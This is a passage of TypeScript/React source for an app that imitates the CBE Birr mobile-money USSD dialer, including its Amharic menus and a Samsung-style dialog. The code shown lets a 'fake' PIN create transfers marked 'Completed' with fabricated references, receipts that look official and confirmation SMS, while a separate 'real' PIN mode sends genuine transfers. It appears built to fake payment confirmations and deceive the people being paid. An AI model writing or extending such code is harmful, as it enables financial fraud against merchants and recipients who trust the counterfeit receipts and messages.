      setUssdInput('');

      setTimeout(() => {
        const now = new Date();
        const isoDate = now.toISOString();
        const dateStr = formatCbeTxDate(now);
        const ftRef = generateDialerTxRef();
        const txnId = ftRef;
        const cbeBankSmsFtRef = mode === 'cbe' ? generateCbeFtRef() : undefined;
        let activeAppLang: 'en' | 'am' = 'en';
        try {
          const savedLang = localStorage.getItem('cbe_app_lang');
          if (savedLang === 'am') activeAppLang = 'am';
        } catch {}
        const hasIpsFee = mode === 'bank' || mode === 'wallet';
        const ipsServiceCharge = hasIpsFee ? Math.max(0.005, +(amt * 0.005).toFixed(5)) : 0;
        const ipsVat = hasIpsFee ? +(ipsServiceCharge * 0.15).toFixed(5) : 0;
        const ipsTotalCharges = hasIpsFee ? +(ipsServiceCharge + ipsVat).toFixed(3) : 0;
        const totalDeductedAmt = hasIpsFee ? +(amt + ipsServiceCharge + ipsVat).toFixed(2) : amt;
        const newBal = Math.max(0, Number((balance - totalDeductedAmt).toFixed(2)));
        const bridge = getDialerBridge();
        let activeDeviceId = pairedDeviceId || '';
        try {
          const manualPairId = (localStorage.getItem(DIALER_MANUAL_PAIR_KEY) || '').trim();
          if (!isValidScopedDeviceId(manualPairId) && typeof bridge?.getBankingStateJson === 'function') {
            const rawNat = String(bridge.getBankingStateJson() || '');
            const natParsed = rawNat ? JSON.parse(rawNat) : null;
            if (natParsed?.deviceId && isValidScopedDeviceId(String(natParsed.deviceId))) {
              activeDeviceId = String(natParsed.deviceId).trim();
            }
          }
        } catch {}
        if (!isValidScopedDeviceId(activeDeviceId)) {
          activeDeviceId = getOrCreateOwnerDeviceId();
        }
        const savedLookupMode: 'cbe' | 'phone' | 'bank' | 'wallet' =
          mode === 'cbe' ? 'cbe' : mode === 'bank' ? 'bank' : mode === 'wallet' ? 'wallet' : 'phone';
        const activeReceiverName =
          receiverNameInput.trim() ||
          ((mode === 'phone' || mode === 'cbe' || mode === 'bank' || mode === 'wallet')
            ? findSavedReceiverName(target, savedLookupMode, entityId)
            : '') ||
          subLabel ||
          target;

        const cleanUserPhone = (phoneNumber || '').replace(/\D/g, '');
        const fullPhone = cleanUserPhone
          ? cleanUserPhone.startsWith('251')
            ? cleanUserPhone
            : `251${cleanUserPhone.replace(/^0+/, '')}`
          : '';

        const txTitle =
          mode === 'airtime'
            ? 'Buy Airtime'
            : mode === 'till'
              ? 'Buy Goods'
              : mode === 'withdraw_atm' || mode === 'withdraw_agent' || mode === 'withdraw_branch'
                ? 'Withdraw Money'
                : mode === 'condo'
                  ? 'Condominium Loan'
                  : mode === 'wallet'
                    ? 'Wallet Transfer'
                    : 'Send Money';

        const creditType =
          mode === 'cbe'
            ? 'CBE Bank Account'
            : mode === 'bank'
              ? subLabel || 'Other Bank'
              : mode === 'wallet'
                ? subLabel || 'Other Wallet'
                : mode === 'airtime'
                  ? `${subLabel || 'Telecom'} Airtime`
                  : mode === 'till'
                    ? 'Merchant Till Account'
                    : mode === 'condo'
                      ? 'Condominium Loan Account'
                      : mode.startsWith('withdraw')
                        ? 'Cash Out Voucher'
                        : 'CBEBirr Account';

        const bankName =
          mode === 'cbe'
            ? 'CBE'
            : mode === 'bank'
              ? subLabel || 'Other Bank'
              : mode === 'wallet'
                ? subLabel || 'Telebirr'
                : undefined;

        const txReason =
          mode === 'bank' || mode === 'wallet'
            ? 'Customer transfer to other banks via IPS'
            : mode === 'phone'
              ? 'Wallet Transfer'
              : mode === 'cbe'
                ? 'Customer transfer to CBE account'
                : txTitle === 'Send Money'
                  ? 'Transfer'
                  : txTitle;

        const txObj = {
          id: ftRef,
          title: txTitle,
          date: dateStr,
          amount: amt.toString(),
          type: 'debit' as const,
          ref: ftRef,
          orderId: ftRef,
          account: target,
          receiverName: activeReceiverName,
          bank: bankName,
          reason: txReason,
          status: 'Completed',
          debitAccountType: 'Customer E-money Account',
          creditAccountType: creditType,
          serviceCharge: ipsServiceCharge > 0 ? ipsServiceCharge.toString() : '0.00',
          vat: ipsVat > 0 ? ipsVat.toString() : '0.00',
          totalCharges: ipsTotalCharges > 0 ? ipsTotalCharges.toString() : '0.00',
          totalPaidAmount: totalDeductedAmt.toFixed(2),
          balanceAfter: newBal,
          dialerMode: mode,
        };

        setBalance(newBal);
        setRecentTransactions((prev) => [txObj, ...prev].slice(0, 500));
        try {
          localStorage.setItem('cbebirr_user_balance', String(newBal));
          const prevTxRaw = localStorage.getItem('cbebirr_transactions');
          const prevTx = prevTxRaw ? JSON.parse(prevTxRaw) : [];
          const nextTx = [txObj, ...(Array.isArray(prevTx) ? prevTx : [])];
          localStorage.setItem('cbebirr_transactions', JSON.stringify(nextTx));

          const pendingRaw = localStorage.getItem('cbebirr_dialer_pending_txs');
          const pendingArr = pendingRaw ? JSON.parse(pendingRaw) : [];
          localStorage.setItem(
            'cbebirr_dialer_pending_txs',
            JSON.stringify([...(Array.isArray(pendingArr) ? pendingArr : []), txObj])
          );
          window.dispatchEvent(new Event('cbe-dialer-tx-applied'));
        } catch {}

        const receiverRecord: SavedReceiver = {
          id: `rec_${Date.now()}`,
          accountNumber: target,
          accountName: activeReceiverName,
          ...(entityId && mode === 'bank' ? { bankId: entityId } : {}),
          ...(entityId && mode === 'wallet' ? { walletId: entityId } : {}),
        };
        if (mode === 'cbe' && activeReceiverName !== target) {
          setSavedAccountReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(target, { ...(map.get(target) || receiverRecord), accountName: activeReceiverName });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        } else if (mode === 'phone' && activeReceiverName !== target) {
          setSavedPhoneReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(target, { ...(map.get(target) || receiverRecord), accountName: activeReceiverName });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        } else if (mode === 'bank' && activeReceiverName !== target) {
          setSavedBankReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === target && (r.bankId === entityId || !r.bankId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === target && (r.bankId === entityId || !r.bankId)
                    ? { ...r, bankId: entityId || r.bankId, accountName: activeReceiverName }
                    : r
                )
              : [receiverRecord, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_bank_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        } else if (mode === 'wallet' && activeReceiverName !== target) {
          setSavedWalletReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === target && (r.walletId === entityId || !r.walletId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === target && (r.walletId === entityId || !r.walletId)
                    ? { ...r, walletId: entityId || r.walletId, accountName: activeReceiverName }
                    : r
                )
              : [receiverRecord, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_wallet_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        }

        const transferReceiptObj = {
          id: ftRef,
          ref: ftRef,
          txnId,
          title: txTitle,
          date: dateStr,
          isoDate,
          amount: amt.toString(),
          type: 'debit',
          account: target,
          receiverName: activeReceiverName,
          senderName: userName || 'CBEBirr Customer',
          senderPhone: fullPhone || phoneNumber || '',
          reason: txObj.reason,
          bank: bankName,
          creditAccountType: txObj.creditAccountType,
          status: 'Completed',
          orderId: ftRef,
          serviceCharge: ipsServiceCharge > 0 ? ipsServiceCharge.toString() : '0.00',
          vat: ipsVat > 0 ? ipsVat.toString() : '0.00',
          totalCharges: ipsTotalCharges > 0 ? ipsTotalCharges.toString() : '0.00',
          totalPaidAmount: totalDeductedAmt.toFixed(2),
        };
        const storedReceiptPayload = {
          ref: ftRef,
          orderId: ftRef,
          amt: amt.toFixed(2),
          date: isoDate,
          rec: target,
          name: activeReceiverName,
          user: userName || 'CBEBirr Customer',
          acc: fullPhone || phoneNumber || '',
          reason: txObj.reason,
          bank: bankName,
          creditAccountType: txObj.creditAccountType,
          status: 'Completed',
          serviceCharge: ipsServiceCharge > 0 ? ipsServiceCharge.toString() : '0.00',
          vat: ipsVat > 0 ? ipsVat.toString() : '0.00',
          totalCharges: ipsTotalCharges > 0 ? ipsTotalCharges.toString() : '0.00',
          totalPaidAmount: totalDeductedAmt.toFixed(2),
        };
        try {
          const receiptJson = JSON.stringify(storedReceiptPayload);
          localStorage.setItem(`cbe_receipt_${ftRef}`, receiptJson);
          if (txnId && txnId !== ftRef) {
            localStorage.setItem(`cbe_receipt_${txnId}`, receiptJson);
          }
          localStorage.setItem('cbe_receipt_latest', receiptJson);
        } catch {}

        try {
          const qrBaseOrigin = getShortQrBaseUrl();
          void persistReceiptReliably(storedReceiptPayload, qrBaseOrigin);
        } catch {}

        try {
          const autoReceiptUrl = buildOfficialReceiptUrl(
            txnId,
            fullPhone,
            amt.toFixed(2),
            activeReceiverName,
            userName || 'CBEBirr Customer',
            target,
            isoDate,
            txObj.reason,
            bankName,
            ipsServiceCharge > 0 ? ipsServiceCharge.toString() : undefined,
            ipsVat > 0 ? ipsVat.toString() : undefined,
            totalDeductedAmt.toFixed(2)
          );
          void sendTransactionSms({
            deviceId: activeDeviceId,
            fullName: userName || 'CBEBirr Customer',
            userPhone: fullPhone,
            amount: amt,
            receiverAccount: target,
            receiverName: activeReceiverName,
            balance: newBal,
            txnId,
            ftRef: cbeBankSmsFtRef,
            receiptUrl: autoReceiptUrl,
            date: now,
            reason: txObj.reason,
            bank: bankName,
            transferLabel: bankName || (mode === 'airtime' ? 'Airtime' : mode === 'till' ? 'Till' : 'CBEBirr'),
            creditAccountType: txObj.creditAccountType,
            serviceCharge: ipsServiceCharge > 0 ? ipsServiceCharge.toFixed(2) : undefined,
            vat: ipsVat > 0 ? ipsVat.toFixed(2) : undefined,
            totalPaid: totalDeductedAmt.toFixed(2),
            bankBrand: 'cbebirr',
            lang: activeAppLang,
          }).catch(() => {});
        } catch {}

        try {
          const bridge = getDialerBridge();
          bridge?.applyTransferToBanking?.(JSON.stringify(txObj));
        } catch {}

        void reportDeviceTransaction({
          txId: ftRef,
          appBrand: 'cbebirr',
          deviceIdOverride: activeDeviceId,
          source: 'dialer',
          senderName: userName || 'CBEBirr Customer',
          senderPhone: fullPhone,
          senderAccount: userAccount || phoneNumber || '',
          title: txTitle,
          txType: 'debit',
          amount: amt,
          totalDeducted: totalDeductedAmt,
          balanceAfter: newBal,
          recipientName: activeReceiverName,
          recipientAccount: target,
          destBank: bankName,
          transferLabel: bankName || (mode === 'airtime' ? 'Airtime' : mode === 'till' ? 'Till' : 'CBEBirr'),
          ref: ftRef,
          reason: txObj.reason,
        }).catch(() => {});

        recordRecentEntry(target, `${activeReceiverName} (${amt} ETB)`, 'outgoing');

        if (mode === 'withdraw_atm' || mode === 'withdraw_branch') {
          const voucherCode = Math.floor(100000 + Math.random() * 899999).toString();
          showUssdAlert(
            `የገንዘብ ማውጫ ኮድ (Voucher): ${voucherCode}\nመጠን: ${amt.toFixed(2)} ብር\nእባክዎ የ CBE Birr ማረጋገጫ መልዕክት ይጠብቁ!`
          );
        } else {
          showUssdAlert(
            'ጥያቄዎ እየተስተናገደ ነዉ::እባክዎ የ CBE Birr ማረጋገጫ መልዕክት ይጠብቁ!'
          );
        }
      }, 750);
    },
    [
      balance,
      findSavedReceiverName,
      pairedDeviceId,
      phoneNumber,
      recordRecentEntry,
      showUssdAlert,
      userAccount,
      userName,
    ]
  );

  // Trigger Call or USSD for a target string
  const triggerDialTarget = useCallback(
    (rawTarget: string, explicitLabel?: string) => {
      if (
        isDialerLocked ||
        (getDialerBridge() as unknown as { isDialerLocked?: () => boolean })?.isDialerLocked?.() === true
      ) {
        setIsDialerLocked(true);
        return;
      }
      const clean = rawTarget.replace(/\s+/g, '');
      if (!clean) return;

      if (clean === '951') {
        void loadBankingState();
        recordRecentEntry('951', '951', 'outgoing');
        setCall951Open(true);
        return;
      }

      const bankPage1Msg = `Select Bank\n${DIALER_BANK_PAGES.page1.map((b) => `${b.num} ${b.label}`).join('\n')}\n8 Next`;

      if (clean === '*847#') {
        try {
          getDialerBridge()?.syncBankingState?.();
        } catch {}
        void loadBankingState();
        setUssdStage('running');
        setTimeout(() => {
          setUssdInput('');
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message:
              'CBE Birr\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት\n4 እቃ ለመግዛት\n5 የክፍያ አገልግሎት\n6 My Acc',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('menu');
        }, 420);
        return;
      }

      if (clean.startsWith('*847*') && clean.endsWith('#')) {
        const parts = clean.slice(5, -1).split('*').filter(Boolean);
        if (parts[0] === '1' && parts[1] === '1') {
          const phoneArg = parts[2] || '';
          const amtArg = parts[3] || '';
          if (!phoneArg) {
            setUssdInput('');
            setUssdDraft({
              mode: 'phone',
              target: '',
              amount: '',
              receiverName: '',
              pinEntered: '',
              message: 'የተቀባዩን ስልክ ቁጥር ያስገቡ',
              okOnly: false,
              inputType: 'number',
            });
            setUssdStage('phone_target');
            return;
          }
          const normPhone = normalizeEthPhone(phoneArg);
          if (amtArg) {
            const amtVal = parseFloat(amtArg);
            if (isNaN(amtVal) || amtVal <= 0) {
              showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
              return;
            }
            if (amtVal > balance) {
              showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
              return;
            }
          }
          performPhoneNameLookup(normPhone, amtArg);
          return;
        }

        if (parts[0] === '1' && parts[1] === '2') {
          const accArg = (parts[2] || '').replace(/\D/g, '');
          const amtArg = parts[3] || '';
          if (!accArg) {
            setUssdInput('');
            setUssdDraft({
              mode: 'cbe',
              target: '',
              amount: '',
              receiverName: '',
              pinEntered: '',
              message: 'Enter CBE Bank Account',
              okOnly: false,
              inputType: 'number',
            });
            setUssdStage('cbe_account');
            return;
          }
          performAccountNameLookup(accArg, amtArg);
          return;
        }

        if (parts[0] === '1' && parts[1] === '3') {
          setUssdInput('');
          setUssdDraft({
            mode: 'condo',
            target: '',
            amount: '',
            receiverName: 'Condominium Loan Repayment',
            pinEntered: '',
            message: 'Enter Condominium Loan Reference',
            okOnly: false,
            inputType: 'text',
          });
          setUssdStage('condo_ref');
          return;
        }

        if (parts[0] === '1' && parts[1] === '4') {
          const rest = parts.slice(2);
          if (rest.length >= 2) {
            // Check direct *847*1*4*{menuPath}*{account}#
            const accArg = rest[rest.length - 1].replace(/[^0-9a-zA-Z]/g, '');
            const menuPathArg = rest.slice(0, -1).join('*');
            const matchedBank = Object.values(BANK_USSD_CONFIG_MAP).find(
              (cfg) => cfg.cbe847MenuPath === menuPathArg
            );
            const matchedOpt = matchedBank
              ? [
                  ...DIALER_BANK_PAGES.page1,
                  ...DIALER_BANK_PAGES.page2,
                  ...DIALER_BANK_PAGES.page3,
                  ...DIALER_BANK_PAGES.page4,
                  ...DIALER_BANK_PAGES.page5,
                ].find((b) => b.bankId === matchedBank.bankId)
              : undefined;
            if (matchedOpt && accArg.length >= (matchedBank?.minAccountLength ?? 6)) {
              performBankNameLookup(matchedOpt.bankId, matchedOpt.label, accArg, '');
              return;
            }
          }
          setUssdInput('');
          setUssdDraft({
            mode: 'bank',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: bankPage1Msg,
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('bank_p1');
          return;
        }

        if (parts[0] === '1' && parts[1] === '5') {
          setUssdInput('');
          setUssdDraft({
            mode: 'wallet',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: `Select Wallet\n${DIALER_WALLETS.map((w) => `${w.num} ${w.label}`).join('\n')}`,
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('wallet_select');
          return;
        }

        if (parts[0] === '1' && parts.length === 1) {
          setUssdInput('');
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message:
              'ይምረጡ\n1 ብር ለመላክ\n2 Transfer to CBE Account\n3 Condominium Loan Repayment\n4 Transfer to Other Bank\n5 Transfer to Other Wallet',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('send_type');
          return;
        }

        if (parts[0] === '2') {
          setUssdInput('');
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: 'ይምረጡ\n1 Request ATM Withdraw Voucher\n2 ብር ለማውጣት\n3 Apply Cash Out at Branch Vou',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('withdraw_menu');
          return;
        }

        if (parts[0] === '3') {
          setUssdInput('');
          setUssdDraft({
            mode: 'airtime',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: 'Please select MNO\n1.Ethio Telecom\n2.Safaricom',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('airtime_mno');
          return;
        }

        if (parts[0] === '4' || parts[0] === '5') {
          setUssdInput('');
          setUssdDraft({
            mode: 'till',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: 'የቲል ቁጥር ያስገቡ',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('till_number');
          return;
        }

        if (parts[0] === '6') {
          void loadBankingState();
          setUssdInput('');
          if (parts[1] === '1') {
            setUssdDraft({
              mode: 'menu',
              target: 'balance',
              amount: '',
              receiverName: '',
              pinEntered: '',
              message: 'የሚስጥር ቁጥር ያስገቡ',
              okOnly: false,
              inputType: 'number',
            });
            setUssdStage('my_acc_balance_pin');
            return;
          }
          if (parts[1] === '2') {
            setUssdDraft({
              mode: 'menu',
              target: 'statement',
              amount: '',
              receiverName: '',
              pinEntered: '',
              message: 'የሚስጥር ቁጥር ያስገቡ',
              okOnly: false,
              inputType: 'number',
            });
            setUssdStage('my_acc_stmt_pin');
            return;
          }
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message:
              'ይምረጡ\n1 ቀሪ ሂሳብ\n2 የሂሳብ ዝርዝር\n3 የሚስጥር ቁጥር ለመቀየር\n4 ቋንቋ ለመቀየር\n5 የሚስጥር ቃል ለመቀየር\n6',
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('my_acc_menu');
          return;
        }

        setUssdInput('');
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message:
            'CBE Birr\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት\n4 እቃ ለመግዛት\n5 የክፍያ አገልግሎት\n6 My Acc',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('menu');
        return;
      }

      if (clean === '*127#' || (clean.startsWith('*127*') && clean.endsWith('#'))) {
        void loadBankingState();
        const phoneMatch = clean.match(/(?:\+?251|0)?(9\d{8}|7\d{8})/);
        if (phoneMatch && phoneMatch[1]) {
          performWalletNameLookup('wallet_telebirr', 'Telebirr', `0${phoneMatch[1]}`, '');
          return;
        }
        setUssdInput('');
        setUssdDraft({
          mode: 'wallet',
          walletId: 'wallet_telebirr',
          subLabel: 'Telebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter Telebirr Phone Number',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_phone');
        return;
      }

      if (clean === '*733#' || (clean.startsWith('*733*') && clean.endsWith('#'))) {
        void loadBankingState();
        const mCbe = clean.match(/^\*733\*3\*1\*1\*([0-9]{9,18})(?:\*\d+)?#$/);
        if (mCbe && mCbe[1]) {
          performAccountNameLookup(mCbe[1], '');
          return;
        }
        const mBank = clean.match(/^\*733\*3\*1\*(?:99\*)*(\d{1,2})\*([A-Za-z0-9]{4,24})(?:\*\d+)?#$/);
        if (mBank && mBank[1] && mBank[2] && mBank[1] !== '1') {
          const menuNum = parseInt(mBank[1], 10);
          const matchedBank = Object.values(BANK_USSD_CONFIG_MAP).find(
            (cfg) => cfg.mpesaSupported && cfg.mpesaMenuNumber === menuNum
          );
          const matchedOpt = matchedBank
            ? [
                ...DIALER_BANK_PAGES.page1,
                ...DIALER_BANK_PAGES.page2,
                ...DIALER_BANK_PAGES.page3,
                ...DIALER_BANK_PAGES.page4,
                ...DIALER_BANK_PAGES.page5,
              ].find((b) => b.bankId === matchedBank.bankId)
            : undefined;
          if (matchedOpt) {
            performBankNameLookup(matchedOpt.bankId, matchedOpt.label, mBank[2], '');
            return;
          }
        }
        const mWallet = clean.match(/(?:\+?251|0)?(7\d{8}|9\d{8})/);
        if (mWallet && mWallet[1]) {
          performWalletNameLookup('wallet_mpesa', 'M-PESA', `0${mWallet[1]}`, '');
          return;
        }
        setUssdInput('');
        setUssdDraft({
          mode: 'wallet',
          walletId: 'wallet_mpesa',
          subLabel: 'M-PESA',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: 'Enter M-PESA Phone Number',
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('wallet_phone');
        return;
      }

      if (clean === '*602#' || (clean.startsWith('*602*') && clean.endsWith('#'))) {
        try {
          getDialerBridge()?.syncBankingState?.();
        } catch {}
        void loadBankingState();
        setUssdStage('running');
        setTimeout(() => {
          setUssdInput('');
          setUssdDraft({
            mode: 'ebirr',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message: EBIRR_SERVICE_SELECT_MSG,
            okOnly: false,
            inputType: 'number',
          });
          setUssdStage('ebirr_service');
        }, 420);
        return;
      }

      if (isUssdOrServiceCode(clean)) {
        setDialValue('');
        const bridge = getDialerBridge();
        if (typeof bridge?.dialCarrierUssd === 'function') {
          bridge.dialCarrierUssd(clean);
        } else if (typeof bridge?.dialUSSD === 'function') {
          bridge.dialUSSD(clean);
        } else if (typeof window !== 'undefined') {
          window.location.href = `tel:${clean.replace(/#/g, '%23')}`;
        }
        return;
      }

      // Normal voice call
      const resolvedLabel =
        explicitLabel ||
        allContacts.find((c) => c.phone === clean || normalizeEthPhone(c.phone) === normalizeEthPhone(clean))?.name ||
        clean;
      recordRecentEntry(clean, resolvedLabel, 'outgoing');
      const bridge = getDialerBridge();
      if (typeof bridge?.placeNormalCall === 'function') {
        bridge.placeNormalCall(clean);
        setStandardCallTarget({ target: clean, label: resolvedLabel });
      } else {
        setStandardCallTarget({ target: clean, label: resolvedLabel });
      }
    },
    [
      allContacts,
      balance,
      isDialerLocked,
      loadBankingState,
      performAccountNameLookup,
      performBankNameLookup,
      performPhoneNameLookup,
      performWalletNameLookup,
      recordRecentEntry,
      showUssdAlert,
    ]
  );

  const handleCallPress = () => {
    const raw = dialValue.trim();
    if (!raw) {
      if (mergedRecents.length > 0) {
        setDialValue(mergedRecents[0].target);
      }
      return;
    }
    triggerDialTarget(raw);
  };

  const resolveDialerCbePinMode = useCallback(
    (
      channel: 'phone' | 'cbe' | 'otherbank',
      enteredPin: string
    ): { valid: boolean; mode: 'real' | 'fake'; realPin: string } => {
      const cleanEntered = String(enteredPin || '').trim();
      const cleanFakePin = /^\d{4}$/.test((userPin || '').trim()) ? (userPin || '').trim() : '6969';
      const isFakePin = cleanEntered === cleanFakePin;

      let realOn = false;
      let savedRealPin = '';
      try {
        const rawNative = String(getDialerBridge()?.getBankingStateJson?.() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          const snap = parsed.syncSnapshotJson ? JSON.parse(String(parsed.syncSnapshotJson)) : {};
          const ext = parsed.bankingExtrasJson ? JSON.parse(String(parsed.bankingExtrasJson)) : {};
          if (channel === 'phone') {
            if (typeof snap.realPhoneTransferEnabled === 'boolean') realOn = snap.realPhoneTransferEnabled;
            else if (typeof ext.realPhoneTransferEnabled === 'boolean') realOn = ext.realPhoneTransferEnabled;
            savedRealPin = String(snap.realPhoneTransferPin || ext.realPhoneTransferPin || '').trim();
          } else if (channel === 'cbe') {
            if (typeof snap.realCbeTransferEnabled === 'boolean') realOn = snap.realCbeTransferEnabled;
            else if (typeof ext.realCbeTransferEnabled === 'boolean') realOn = ext.realCbeTransferEnabled;
            savedRealPin = String(snap.realCbeTransferPin || ext.realCbeTransferPin || '').trim();
          } else {
            if (typeof snap.realBankTransferEnabled === 'boolean') realOn = snap.realBankTransferEnabled;
            else if (typeof ext.realBankTransferEnabled === 'boolean') realOn = ext.realBankTransferEnabled;
            savedRealPin = String(snap.realBankTransferPin || ext.realBankTransferPin || '').trim();
          }
        }
        if (channel === 'phone') {
          if (!realOn && localStorage.getItem('cbebirr_real_phone_transfer_enabled') === '1') realOn = true;
          if (!savedRealPin) savedRealPin = (localStorage.getItem('cbebirr_real_phone_transfer_pin') || '').trim();
        } else if (channel === 'cbe') {
          if (!realOn && localStorage.getItem('cbebirr_real_transfer_enabled') === '1') realOn = true;
          if (!savedRealPin) savedRealPin = (localStorage.getItem('cbebirr_real_transfer_pin') || '').trim();
        } else {
          if (!realOn && localStorage.getItem('cbebirr_real_other_bank_transfer_enabled') === '1') realOn = true;
          if (!savedRealPin) savedRealPin = (localStorage.getItem('cbebirr_real_other_bank_transfer_pin') || '').trim();
        }
      } catch {}

      const hasCustomRealPin = /^\d{4,6}$/.test(savedRealPin) && savedRealPin !== cleanFakePin;
      const shouldRunReal =
        realOn &&
        !isFakePin &&
        cleanEntered.length >= 4 &&
        cleanEntered.length <= 6 &&
        (!hasCustomRealPin || cleanEntered === savedRealPin);

      if (shouldRunReal) {
        return {
          valid: true,
          mode: 'real',
          realPin: hasCustomRealPin ? savedRealPin : cleanEntered,
        };
      }
      if (isFakePin) {
        return { valid: true, mode: 'fake', realPin: '' };
      }
      return { valid: false, mode: 'fake', realPin: '' };
    },
    [userPin]
  );

  // Handle "Send" inside Samsung One UI USSD Dialog (Matches Exact Screenshot Flows)
  const handleUssdSend = (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (lookupBusyRef.current) return;
    const val = ussdInput.trim();

    if (ussdStage === 'alert') {
      closeUssdSession();
      return;
    }

    if (!val) return;
    setUssdInput('');

    // ==================== EBIRR *602# USSD FLOW (SEPARATE FROM CBEBIRR *847#) ====================
    if (ussdStage === 'ebirr_service') {
      if (val === '1') {
        setUssdDraft({
          mode: 'ebirr',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: EBIRR_PIN_PROMPT_MSG,
          okOnly: false,
          inputType: 'number',
        });
        setUssdStage('ebirr_pin');
        return;
      }
      if (['2', '3', '4', '5'].includes(val)) {
        showUssdAlert('error occurred, please try again later');
        return;
      }
      setUssdDraft((prev) => ({
        ...prev,
        message: EBIRR_SERVICE_SELECT_MSG,
        okOnly: false,
        inputType: 'number',
      }));
      return;
    }

    if (ussdStage === 'ebirr_pin') {
      void loadBankingState();
      try {
        const rawNative = String(getDialerBridge()?.getBankingStateJson?.() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          const eSnap = parsed.ebirrSyncSnapshotJson ? JSON.parse(String(parsed.ebirrSyncSnapshotJson)) : {};
          const eExt = parsed.ebirrExtrasJson ? JSON.parse(String(parsed.ebirrExtrasJson)) : {};
          const livePin = String(eSnap?.pin || eExt?.pin || '').trim();
          if (livePin) localStorage.setItem('ebirr_ussd_pin_v1', livePin);
          if (parsed.ebirrSyncSnapshotJson) {
            const existingRaw = localStorage.getItem(EBIRR_USER_PROFILE_KEY);
            const existingProf = existingRaw ? (JSON.parse(existingRaw) as Record<string, unknown>) : {};
            const liveBal =
              typeof eSnap.balanceRaw === 'string' && eSnap.balanceRaw.trim()
                ? eSnap.balanceRaw.trim()
                : typeof eSnap.balance === 'number' && Number.isFinite(eSnap.balance)
                  ? String(eSnap.balance)
                  : existingProf.balance || '0.00';
            localStorage.setItem(
              EBIRR_USER_PROFILE_KEY,
              JSON.stringify({
                ...existingProf,
                name: eSnap.userName || existingProf.name || 'Ebirr User',
                accountName: eSnap.userAccount || existingProf.accountName || '',
                phoneNumber: eSnap.phoneNumber ?? existingProf.phoneNumber ?? '',
                currency: eSnap.currency || existingProf.currency || 'ETB',
                balance: liveBal,
                savedReceivers: Array.isArray(eSnap.savedReceivers) ? eSnap.savedReceivers : existingProf.savedReceivers || [],
              })
            );
            const liveAccId = String(eSnap.accountId || eSnap.userAccount || '').trim();
            if (liveAccId) localStorage.setItem(EBIRR_ACCOUNT_ID_KEY, liveAccId);
          }
        }
      } catch {}
      if (!verifyEbirrUssdPin(val)) {
        showUssdAlert('Invalid PIN. Please try again.');
        return;
      }
      try {
        localStorage.setItem('ebirr_ussd_pin_v1', val.trim());
      } catch {}
      setUssdDraft({
        mode: 'ebirr',
        target: '',
        amount: '',
        receiverName: '',
        pinEntered: '',
        message: EBIRR_MAIN_MENU_MSG,
        okOnly: false,
        inputType: 'number',
      });
      setUssdStage('ebirr_menu');
      return;
    }

    if (ussdStage === 'ebirr_menu') {
      if (val === '1') {
        try {
          const rawNative = String(getDialerBridge()?.getBankingStateJson?.() || '');
          if (rawNative) {
            const parsed = JSON.parse(rawNative);
            if (parsed.ebirrSyncSnapshotJson) {
              const eSnap = JSON.parse(String(parsed.ebirrSyncSnapshotJson));
              const existingRaw = localStorage.getItem(EBIRR_USER_PROFILE_KEY);
              const existingProf = existingRaw ? (JSON.parse(existingRaw) as Record<string, unknown>) : {};
              const liveBal =
                typeof eSnap.balanceRaw === 'string' && eSnap.balanceRaw.trim()
                  ? eSnap.balanceRaw.trim()
                  : typeof eSnap.balance === 'number' && Number.isFinite(eSnap.balance)
                    ? String(eSnap.balance)
                    : existingProf.balance || '0.00';
              localStorage.setItem(
                EBIRR_USER_PROFILE_KEY,
                JSON.stringify({
                  ...existingProf,
                  name: eSnap.userName || existingProf.name || 'Ebirr User',
                  accountName: eSnap.userAccount || existingProf.accountName || '',
